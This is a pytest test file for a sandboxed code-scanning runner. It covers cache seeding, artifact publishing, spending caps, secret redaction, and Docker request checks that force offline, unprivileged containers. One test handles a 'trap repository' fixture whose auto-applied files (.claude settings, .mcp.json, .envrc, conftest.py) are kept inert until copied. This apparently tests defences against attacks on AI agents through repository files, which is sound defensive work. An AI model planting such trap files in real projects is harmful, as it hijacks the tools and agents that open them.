                          run_container=lambda name, argv, **kw: calls.append((name, argv, kw)) or 0, sink=None)
    assert scan_env(ctx)["CODECOP_LEARNINGS_DIR"] == "/out/learnings"
    seed_learnings(ctx, [("src", "/src", True), ("out", "/out", False)])
    (name, argv, kw), = calls
    assert name == "learnings-seed" and kw["mounts"] == [("out", "/out", False)] and kw["networks"] == []
    assert json.loads(kw["stdin"])["entries"] == [entry] and "/out/learnings/seed.json" in argv[-1]
    calls.clear()
    seed_learnings(SimpleNamespace(**{**vars(ctx), "job": {**FIXTURE["job"], "learnings": None}}), [("out", "/out", False)])
    assert calls == []


def test_merged_pull_requests_of_the_job_are_written_for_the_history_learnings():
    from types import SimpleNamespace
    from codecop_runner.phases.scan import seed_history_pulls
    calls = []
    pulls = [{"number": 7, "title": "Fix the missing entry", "body": "It was never listed.", "merged_at": "2026-11-02"}, "not a pull"]
    ctx = SimpleNamespace(job={**FIXTURE["job"], "history_pulls": pulls}, SCAN_UID="10001", sink=None,
                          run_container=lambda name, argv, **kw: calls.append((name, argv, kw)) or 0)
    seed_history_pulls(ctx, [("src", "/src", True), ("out", "/out", False)])
    (name, argv, kw), = calls
    assert name == "history-pulls-seed" and kw["mounts"] == [("out", "/out", False)] and kw["networks"] == []
    assert json.loads(kw["stdin"])["pulls"] == pulls[:1] and "/out/learnings/history_pulls.json" in argv[-1]
    calls.clear()
    seed_history_pulls(SimpleNamespace(**{**vars(ctx), "job": {**FIXTURE["job"], "history_pulls": None}}), [("out", "/out", False)])
    assert calls == []


def test_history_state_is_seeded_before_a_full_scan_and_returned_after_it():
    from types import SimpleNamespace
    from codecop_runner.job import Job
    from codecop_runner.phases.scan import HISTORY_STATE_BYTES, seed_history_state
    calls = []
    state = {"version": 1, "head": "a" * 40, "pairs": [{"fix": "b" * 40, "at": 1, "s": "fix: x"}], "counts": {"trusted": 1}}
    ctx = SimpleNamespace(job={**FIXTURE["job"], "kind": "scan", "history_state": state}, SCAN_UID="10001", sink=None,
                          run_container=lambda name, argv, **kw: calls.append((name, argv, kw)) or 0)
    seed_history_state(ctx, [("src", "/src", True), ("out", "/out", False)])
    (name, argv, kw), = calls
    assert name == "history-state-seed" and kw["mounts"] == [("out", "/out", False)] and kw["networks"] == []
    assert json.loads(kw["stdin"]) == state and "/out/learnings/history_state.json" in argv[-1]
    # none kept, not a state, too large, or not a full scan: nothing written (what the out dir holds stays)
    for job in ({"history_state": None}, {"history_state": {"head": "x"}}, {"history_state": {"version": True}},
                {"history_state": {"version": 1, "pairs": ["x" * 1000] * (HISTORY_STATE_BYTES // 1000)}},
                {"history_state": state, "kind": "pr_scan"}):
        calls.clear()
        seed_history_state(SimpleNamespace(**{**vars(ctx), "job": {**FIXTURE["job"], "kind": "scan", **job}}), [("out", "/out", False)])
        assert calls == []

    # after the scan: the CLI's updated state goes back as the artifact history_state.json, a full scan's only
    def published(kind: str, files: dict) -> dict:
        job = Job.__new__(Job)
        job.artifacts, job.redactor = {}, (lambda t: t)
        job.ctx = SimpleNamespace(job={**FIXTURE["job"], "kind": kind}, out_container=lambda: "reader", audit_exec=False,
                                  opts=SimpleNamespace(artifacts_dir=None), docker=SimpleNamespace(copy_out=lambda c, p: files))
        assert job.publish().ok
        return job.artifacts
    raw = json.dumps(state).encode()
    assert published("scan", {"learnings/history_state.json": raw})["history_state.json"] == raw
    assert "history_state.json" not in published("pr_scan", {"learnings/history_state.json": raw})
    assert "history_state.json" not in published("scan", {"learnings/history_state.json": b"not json"})
    assert "history_state.json" not in published("scan", {"learnings/history_state.json": b"{" + b" " * HISTORY_STATE_BYTES + b"}"})
    assert "history_state.json" not in published("scan", {})


def test_file_cache_is_seeded_before_a_scan_and_a_full_scans_returned_after_it():
    import base64
    import gzip
    import hashlib
    from types import SimpleNamespace
    from codecop_runner.job import Job
    from codecop_runner.phases.scan import FILE_CACHE_BYTES, FILE_CACHE_PATH, scan_env, seed_file_cache
    store = gzip.compress(b'{"format": 1, "stamp": "x", "entries": {}}')
    spec = {"name": "file_cache.json.gz", "bytes": len(store), "sha256": hashlib.sha256(store).hexdigest()}
    calls, events = [], []
    sink = SimpleNamespace(event=lambda *a, **kw: events.append((a, kw)))
    ctx = SimpleNamespace(job={**FIXTURE["job"], "kind": "pr_scan", "file_cache": spec}, SCAN_UID="10001", sink=sink,
                          file_cache=lambda: store, run_container=lambda name, argv, **kw: calls.append((name, argv, kw)) or 0)
    seed_file_cache(ctx, [("src", "/src", True), ("out", "/out", False)])
    (name, argv, kw), = calls
    assert name == "file-cache-seed" and kw["mounts"] == [("out", "/out", False)] and kw["networks"] == []
    assert base64.b64decode(kw["stdin"]) == store and "/out/" + FILE_CACHE_PATH in argv[-1]
    # none named, no download, a download that fails, bytes that do not match, not gzip, too large, not a scan: nothing written
    for job, get in (({"file_cache": None}, lambda: store), ({}, None), ({}, lambda: 1 / 0), ({"file_cache": {**spec, "sha256": "0" * 64}}, lambda: store),
                     ({"file_cache": {**spec, "sha256": ""}}, lambda: b"not gzip"),
                     ({"file_cache": {**spec, "sha256": ""}}, lambda: b"\x1f\x8b" + b"x" * FILE_CACHE_BYTES), ({"kind": "map"}, lambda: store)):
        calls.clear()
        seed_file_cache(SimpleNamespace(**{**vars(ctx), "file_cache": get, "job": {**ctx.job, **job}}), [("out", "/out", False)])
        assert calls == []
    assert len(events) >= 3, "a cache that could not be used is said, never a failed job"
    ctx2 = SimpleNamespace(job={**FIXTURE["job"], "kind": "scan"}, networks={"sbx": "s", "ctl": "c"}, console=False, agent_mode="free",
                           limits=SimpleNamespace(sandbox_cpus=1, sandbox_memory_bytes=2**30), secrets={})
    assert scan_env(ctx2)["CODECOP_FILE_CACHE"] == "/out/" + FILE_CACHE_PATH, "the CLI reads and writes the store in the out dir"

    # after the scan: the CLI's updated store goes back as the artifact file_cache.json.gz, a full scan's only, and only
    # when the scan step finished
    def published(kind: str, files: dict, exits=None) -> dict:
        job = Job.__new__(Job)
        job.artifacts, job.redactor = {}, (lambda t: t)
        job.ctx = SimpleNamespace(job={**FIXTURE["job"], "kind": kind}, out_container=lambda: "reader", audit_exec=False,
                                  step_exits={"scan": 0} if exits is None else exits,
                                  opts=SimpleNamespace(artifacts_dir=None), docker=SimpleNamespace(copy_out=lambda c, p: files))
        assert job.publish().ok
        return job.artifacts
    assert published("scan", {FILE_CACHE_PATH: store})["file_cache.json.gz"] == store
    assert "file_cache.json.gz" not in published("pr_scan", {FILE_CACHE_PATH: store})
    assert "file_cache.json.gz" not in published("scan", {FILE_CACHE_PATH: store}, exits={})
    assert "file_cache.json.gz" not in published("scan", {FILE_CACHE_PATH: b"not gzip"})
    assert "file_cache.json.gz" not in published("scan", {})


def test_prove_doc_matches_contract_and_phases():
    import io
    import tarfile
    from types import SimpleNamespace
    from codecop_runner.local import build_prove_doc
    from codecop_runner.phases import load_phases
    from codecop_runner.phases.prove import pack
    schema = json.loads((ROOT / "schemas/runner_job.schema.json").read_text())
    doc = build_prove_doc(b"x" * 10, ["codecop", "bench", "/work", "--out", "/out"], "postgres", Limits())
    assert required_keys(schema, doc) == [] and doc["secrets"]["git"] is None and doc["secrets"]["agent"] is None
    ctx = SimpleNamespace(job=doc["job"])
    assert [p.__class__.__name__ for p in load_phases() if p.applies(ctx)] == ["ProvePhase"]
    blob = pack({"bench.json": b"{}", "postgres/rank.json": b"[]"}, 10**6)
    with tarfile.open(fileobj=io.BytesIO(blob), mode="r:gz") as t:
        assert sorted(t.getnames()) == ["bench.json", "postgres/rank.json"]
    import os
    assert pack({"big": os.urandom(5000)}, 1000) is None


def test_assist_doc_matches_contract_and_phases():
    from types import SimpleNamespace
    from codecop_runner.phases import load_phases
    from codecop_runner.phases.assist import config_toml
    schema = json.loads((ROOT / "schemas/runner_job.schema.json").read_text())
    settings = {"sandbox_idle_s": 1800, "sandbox_start_timeout_s": 1800, "statement_timeout_s": 30, "call_seconds": 120,
                "max_candidates": 6}
    job = {**FIXTURE["job"], "kind": "assist", "assist": {"engine": "", "scan_job_id": "job_1", "scan_sha": "a" * 40,
                                                          "settings": settings}}
    assert required_keys(schema, {**FIXTURE, "job": job}) == []
    assert [p.__class__.__name__ for p in load_phases() if p.applies(SimpleNamespace(job=job))] == ["AssistPhase"]
    import tomllib
    assert tomllib.loads(config_toml(settings))["assist"] == settings


def test_a_sizes_job_runs_the_sizes_inbox_on_an_empty_out_volume():
    """job.assist.mode sizes (no repository, no scan): no seed from a state volume, no saved test data; the CLI serves
    sizes asks (`assist serve --sizes`) on the job's sandbox network; asks of kind sizes go into its inbox."""
    from types import SimpleNamespace
    from codecop_runner.phases import load_phases
    from codecop_runner.phases.assist import AssistPhase, Serve
    schema = json.loads((ROOT / "schemas/runner_job.schema.json").read_text())
    settings = {"sandbox_idle_s": 60, "sandbox_start_timeout_s": 1800, "statement_timeout_s": 30, "call_seconds": 120,
                "max_candidates": 6, "sizes_max_rows": 4_000_000, "sizes_max_gb": 3, "sizes_max_s": 420, "sizes_timeout_s": 60}
    job = {**FIXTURE["job"], "kind": "assist", "repo": None,
           "assist": {"mode": "sizes", "engine": "", "scan_job_id": None, "scan_sha": "", "settings": settings}}
    assert required_keys(schema, {**FIXTURE, "job": job}) == []
    assert [p.__class__.__name__ for p in load_phases() if p.applies(SimpleNamespace(job=job))] == ["AssistPhase"]
    ran, cp = [], []

    class Docker:
        def run(self, *args, **kw):
            if args[:1] == ("cp",):
                cp.append(kw.get("input"))
            return SimpleNamespace(returncode=0)

        def read_file(self, *a):
            return b""

        def copy_out(self, *a):
            return {}

    class Client:
        def asks_next(self, jid):
            return {"asks": [{"id": "ask_0123456789ab", "kind": "sizes", "inputs": {"request": {"engine": "postgres"}}}], "stop": "idle_cap"}

    serve_box = {}

    def run_container(role, argv, **kw):
        ran.append((role, argv, kw))
        if role == "assist":
            kw["on_line"]("12:00:00 serving /out (inbox /out/assist/inbox; sizes asks)")
            import time
            for _ in range(50):
                if serve_box["s"].taken:
                    break
                time.sleep(0.05)
        return 0
    ctx = SimpleNamespace(job=job, seed_from="", assist_client=Client(), volumes={"out": "vol-out"}, run_container=run_container,
                          SCAN_UID="10001", networks={"ctl": "c", "sbx": "s"}, opts=SimpleNamespace(), docker=Docker(),
                          gateway=SimpleNamespace(open=lambda r: None, close=lambda r: None), testdata=object(),
                          sink=SimpleNamespace(event=lambda *a, **k: None, line=lambda *a, **k: None), cname=lambda r: f"qj-{r}",
                          labels={}, image="job:latest", containers=[], reader=lambda: "reader", cancelled=lambda: False,
                          limits=SimpleNamespace(sandbox_cpus=2, sandbox_memory_bytes=2**30), console=False, agent_mode="free",
                          audit_exec=False, cancel_reason="")
    real_init = Serve.__init__

    def init(self, *a, **k):
        real_init(self, *a, **k)
        serve_box["s"] = self
    import codecop_runner.phases.assist as A
    A.Serve.__init__ = init
    try:
        res = AssistPhase().run(ctx)
    finally:
        A.Serve.__init__ = real_init
    assert res.ok, res.message
    roles = [r for r, _, _ in ran]
    assert roles == ["assist"], "no seed container: nothing is copied from a state volume"
    (role, argv, kw), = ran
    assert argv == ["codecop", "assist", "serve", "--out", "/out", "--sizes"] and kw["networks"] == ["c", "s"]
    assert serve_box["s"].taken == ["ask_0123456789ab"] and any(b and b"ask_0123456789ab" in b for b in cp)


def test_fetch_checks_out_a_branch():
    from codecop_runner.phases.fetch import branch_for
    assert branch_for({"ref": "refs/heads/main"}) == "main"
    assert branch_for({"ref": "refs/heads/pr/clean"}) == "pr/clean"
    assert branch_for({"ref": "refs/pull/7/head", "pr_number": 7, "pr": {"fail_on": "high"}}) == "pull/7"
    assert branch_for({"ref": "refs/pull/7/head", "pr": {"head_ref": "feature/x"}}) == "feature/x"
    assert branch_for({"ref": "HEAD"}) == "@default" and branch_for({"ref": "refs/heads/a..b"}) == ""


def test_events_take_the_consoles_shape(tmp_path):
    from codecop_runner.events import LocalSink
    s = LocalSink(redact.Redactor(["supersecretvalue"]), tmp_path, echo=False)
    s.event("gateway", "security.docker_denied", stage="kinds", status="denied", data={"password": "x", "v": "supersecretvalue"})
    s.event("scan", "Bad Type!", data={"big": "y" * 20000})
    a, b = s.all_events
    assert (a["phase"], a["stage"], a["status"]) == ("prepare", "", "progress") and "password" not in a["data"]
    assert a["data"]["v"] == "[redacted]" and a["data"]["stage"] == "kinds"
    assert b["type"] == "runner.event" and b["data"]["truncated"] is True
    from codecop_runner.events import LOG_CHUNK_BYTES, pieces
    big = "é" * 70_000 + "\n" + "line\n" * 30_000 + "x" * 200_000       # an oversized chunk loses nothing and keeps its order
    assert "".join(pieces(big)) == big and max(len(p.encode()) for p in pieces(big)) <= LOG_CHUNK_BYTES < 65_536


# ---- the trap repository: inert in the tree, live only in a test's copy ------------------------------------------------
def test_trap_fixture_is_inert_in_the_tree_and_live_in_a_copy(tmp_path):
    from trap_fixture import FIXTURE, materialise
    live = {".claude", ".mcp.json", ".envrc", ".tool-versions", ".gitattributes", "conftest.py"}
    assert not live & {p.name for p in FIXTURE.rglob("*")}, "a file some tool applies on its own is stored under its real name"
    repo = materialise(tmp_path / "trap")
    names = {p.name for p in repo.iterdir()}
    assert live <= names, live - names
    assert (repo / ".claude" / "settings.json").is_file()
    assert not [p for p in repo.rglob("*") if p.name.startswith(("dot-", "inert-"))]


def test_the_logic_step():
    """The change's logic per entry point (`codecop ci logic`): before the proof list, never failing the job, off with
    proof on pull requests; it reads the job's model only in agent mode and within logic.max_usd; the pull request's
    title and description are written where it reads them."""
    from types import SimpleNamespace
    from codecop_runner import agentenv
    from codecop_runner.phases.scan import logic_env, pr_steps, seed_logic
    ctx = SimpleNamespace(job=FIXTURE["job"], fetched={"base_ref": "main"}, base_out="", agent_mode="agent", console=True, cli_has=lambda w: True)
    steps = pr_steps(ctx, ["/out"])
    (step,) = [s for s in steps if s[0] == "logic"]
    assert step == ("logic", ["codecop", "ci", "logic", f"/src/{FIXTURE['job']['repo']['name']}", "--out", "/out", "--base", "origin/main"], False)
    assert [s[0] for s in steps].index("logic") < [s[0] for s in steps].index("proofs")
    off = SimpleNamespace(**{**ctx.__dict__, "job": {**FIXTURE["job"], "pr": {**FIXTURE["job"]["pr"], "proof": {"mode": "off"}}}})
    assert "logic" not in [s[0] for s in pr_steps(off, ["/out"])]
    old_cli = SimpleNamespace(**{**ctx.__dict__, "cli_has": lambda w: w != "ci logic"})
    assert "logic" not in [s[0] for s in pr_steps(old_cli, ["/out"])]
    secrets = {"agent": {"key": "k", "provider": "anthropic"}}
    job = {**FIXTURE["job"], "pr": {**FIXTURE["job"]["pr"], "logic_usd": 0.3}}
    base = {"X": "1", **agentenv.env(job, secrets["agent"])}
    env = logic_env(SimpleNamespace(job=job, agent_mode="agent", secrets=secrets), dict(base))
    assert env["CODECOP_LOGIC_USD"] == "0.3" and env["ANTHROPIC_API_KEY"] == "job" and "CODECOP_LOGIC" not in env
    zero = logic_env(SimpleNamespace(job={**job, "pr": {**job["pr"], "logic_usd": 0}}, agent_mode="agent", secrets=secrets), dict(base))
    assert zero == {"X": "1", "CODECOP_LOGIC": "off"}
    assert logic_env(SimpleNamespace(job=job, agent_mode="free", secrets=secrets), {"X": "1"}) == {"X": "1", "CODECOP_LOGIC": "off"}
    ran = []
    seeded = SimpleNamespace(job={**job, "pr": {**job["pr"], "title": "Orders", "body": "Refuses empty orders."}}, SCAN_UID="1:1",
                             run_container=lambda role, argv, **kw: ran.append((role, argv[-1], kw["stdin"])) or 0, sink=None)
    seed_logic(seeded, [("vol", "/out", False)])
    assert ran[0][0] == "logic-seed" and ran[0][1].endswith("/out/logic/pr.json")
    assert json.loads(ran[0][2]) == {"title": "Orders", "body": "Refuses empty orders."}


def test_the_proof_step_picks_with_the_job_s_model_only_when_one_is_set_up():
    from types import SimpleNamespace
    from codecop_runner import agentenv
    from codecop_runner.job import spent_on
    from codecop_runner.phases.scan import proof_picks, proofs_env, seed_proofs
    job = {**FIXTURE["job"], "pr": {**FIXTURE["job"]["pr"], "proof": {"mode": "report"}}}
    secrets = {"agent": {"key": "k", "provider": "anthropic"}}
    ctx = SimpleNamespace(job=job, agent_mode="agent", secrets=secrets)
    base = {"X": "1", **agentenv.env(job, secrets["agent"])}
    env = proofs_env(ctx, dict(base))
    # a model is set up: the agent's settings stay (placeholders; the gateway adds the key) and the step is told its cap
    assert proof_picks(ctx) and env["CODECOP_PROOF_PICK"] == "model" and env["CODECOP_PROOF_PICK_USD"] == "1" and env["ANTHROPIC_API_KEY"] == "job"
    # no model (a free look, a job a person sent with no agent), or the job says no: the step cannot spend
    free = SimpleNamespace(job=job, agent_mode="free", secrets=secrets)
    assert not proof_picks(free) and "CODECOP_PROOF_PICK" not in proofs_env(free, {"X": "1"})
    off = SimpleNamespace(job={**job, "pr": {**job["pr"], "proof": {"mode": "report", "pick": False}}}, agent_mode="agent", secrets=secrets)
    got = proofs_env(off, dict(base))
    assert not proof_picks(off) and got == {"X": "1"}
    capped = SimpleNamespace(job={**job, "pr": {**job["pr"], "proof": {"pick_usd": 0.25}}}, agent_mode="agent", secrets=secrets)
    assert proofs_env(capped, {})["CODECOP_PROOF_PICK_USD"] == "0.25"
    # the pick that came with the change is written where the proof step reads it
    ran = []
    seeded = SimpleNamespace(job={**job, "proofs": {"records": [{"id": "prf_1"}], "pick": {"base": "b", "head": "h", "rows": []}}}, SCAN_UID="1:1",
                             run_container=lambda role, argv, **kw: ran.append((role, argv[-1], kw["stdin"])) or 0, sink=None)
    seed_proofs(seeded, [("vol", "/out", False)])
    assert [(r[0], r[1].rsplit("/", 1)[-1]) for r in ran] == [("proofs-seed-came", "came.jsonl"), ("proofs-seed-pick", "pick.json")]
    assert json.loads(ran[1][2]) == {"base": "b", "head": "h", "rows": []}
    # the job's spend, split: what the model's pick cost is the proof step's, the rest the review's
    files = {"proofs.json": json.dumps({"summary": {"ran": {"rows": 2, "records": 2, "seconds": 3.0, "agent_calls": 1, "spent_usd": 0.12},
                                                    "picked": {"by": "model"}}}).encode()}
    assert spent_on(1.0, files) == {"review_usd": 0.88, "proof_usd": 0.12,
                                    "proof": {"rows": 2, "records": 2, "seconds": 3.0, "agent_calls": 1, "picked_by": "model"}}
    assert spent_on(1.0, {})["proof_usd"] is None


def test_a_local_job_is_seeded_with_the_learnings_file_as_the_console_would(tmp_path):
    from codecop_runner.local import learnings_of
    entry = {"id": "L-0000abcd", "kind": "expect", "about": ["file:app/orders.py"], "text": "Expected: orders", "status": "active"}
    f = tmp_path / "learnings.json"
    f.write_text(json.dumps({"entries": [entry, "not an entry"]}))
    assert learnings_of(str(f)) == [entry]
    f.write_text(json.dumps([entry]))
    assert learnings_of(str(f)) == [entry]
    f.write_text("{not json")
    assert learnings_of(str(f)) is None and learnings_of(None) is None and learnings_of(str(tmp_path / "none.json")) is None


def test_the_sizes_settings_reach_ci_proofs():
    """proof.query_memory_mb, proof.ci_sizes_max and proof.sizes_max_rows (job.pr.proof) become `ci proofs` flags, each only
    when the job document has it; a pick budget of 0 (proof.pick_usd) means the step cannot spend."""
    from types import SimpleNamespace
    from codecop_runner.phases.scan import pr_steps, proof_picks, sizes_flags
    assert sizes_flags({}) == []
    assert sizes_flags({"query_memory_mb": 80, "sizes_max": 0, "sizes_max_rows": 50_000}) == [
        "--query-memory-mb", "80", "--sizes-max", "0", "--sizes-max-rows", "50000"]
    assert sizes_flags({"query_memory_mb": 0, "sizes_max": True, "sizes_max_rows": "9"}) == []
    ctx = SimpleNamespace(job={**FIXTURE["job"], "pr": {**FIXTURE["job"]["pr"], "proof": {"mode": "report", "sizes_max": 1, "sizes_max_rows": 50_000}}},
                          fetched={"base_ref": "main"}, cli_has=lambda w: True, base_out="", agent_mode="agent", console=True)
    (step,) = [s for s in pr_steps(ctx, ["/out"]) if s[0] == "proofs"]
    assert step[1][-4:] == ["--sizes-max", "1", "--sizes-max-rows", "50000"]
    job = {**FIXTURE["job"], "pr": {**FIXTURE["job"]["pr"], "proof": {"pick_usd": 0}}}
    assert not proof_picks(SimpleNamespace(job=job, agent_mode="agent"))
    assert proof_picks(SimpleNamespace(job={**job, "pr": {**job["pr"], "proof": {"pick_usd": 0.5}}}, agent_mode="agent"))


def test_execution_default_and_runner_restrictions(monkeypatch):
    from types import SimpleNamespace
    from codecop_runner.phases.scan import exec_env

    monkeypatch.delenv("CODECOP_EXEC_LEVEL", raising=False)
    doc, _ = build_doc("https://github.com/example/demo", pr=None, ref=None, free=True, budget=None, engine="auto")
    assert doc["job"]["exec"]["level"] == "functions"
    ctx = SimpleNamespace(job={"id": "sample"}, networks={})
    assert exec_env(ctx)["CODECOP_EXEC_LEVEL"] == "functions"
    ctx.job["exec"] = {"level": "snippets"}
    assert exec_env(ctx)["CODECOP_EXEC_LEVEL"] == "snippets"
    ctx.job["pr"] = {"fork": True}
    assert exec_env(ctx)["CODECOP_EXEC_LEVEL"] == "replay"


def test_package_install_programs_match_cli():
    from codecop import godeps, wheelset
    wheels = wheelset.command("wheels-" + "a" * 32, ["idna==3.10"])
    go = ["sh", "-c", godeps.GO_SCRIPT, "modules", "YQ==", ""]
    for cmd in (wheels, go):
        assert df.install_cmd_ok(cmd)
        assert not df.install_cmd_ok(cmd + ["extra"])
        assert not df.install_cmd_ok([*cmd[:-1], "not base64"])
        assert not df.install_cmd_ok([cmd[0], "other", *cmd[2:]])
    assert not df.install_cmd_ok([*wheels[:4], "/tmp/other", *wheels[5:]])


@pytest.mark.parametrize("lang", ["rust", "java"])
def test_compiled_package_job(lang):
    from codecop import javapackage, rustpackage
    adapter = rustpackage if lang == "rust" else javapackage
    installer = [adapter.CARGO_SCRIPT, "cargo"] if lang == "rust" else [adapter.JAVA_SCRIPT, "deps"]
    cmd = ["sh", "-c", *installer, "YWJj"]
    body = {**_exec_body(INSTALL, cmd, Binds=["qj-cache:/cache"]), "Image": adapter.IMAGE}
    updated, volumes = df.rewrite_create(body, WITH_PIP)
    assert volumes == ["qj-cache"] and updated["HostConfig"]["NetworkMode"] == WITH_PIP.install_network
    with pytest.raises(df.Denied):
        df.rewrite_create(body, CTX)
    with pytest.raises(df.Denied):
        df.rewrite_create({**body, "Image": "node"}, WITH_PIP)
    assert not df.install_cmd_ok(cmd + ["extra"])
    assert not df.install_cmd_ok([*cmd[:-1], "a" * 120001])
    offline = {**_exec_body(EXEC, Binds=["qj-cache:/deps:ro"]), "Image": adapter.IMAGE}
    updated, _ = df.rewrite_create(offline, WITH_PIP)
    assert updated["HostConfig"]["NetworkMode"] == "none"
    assert updated["User"] == "65534:65534"
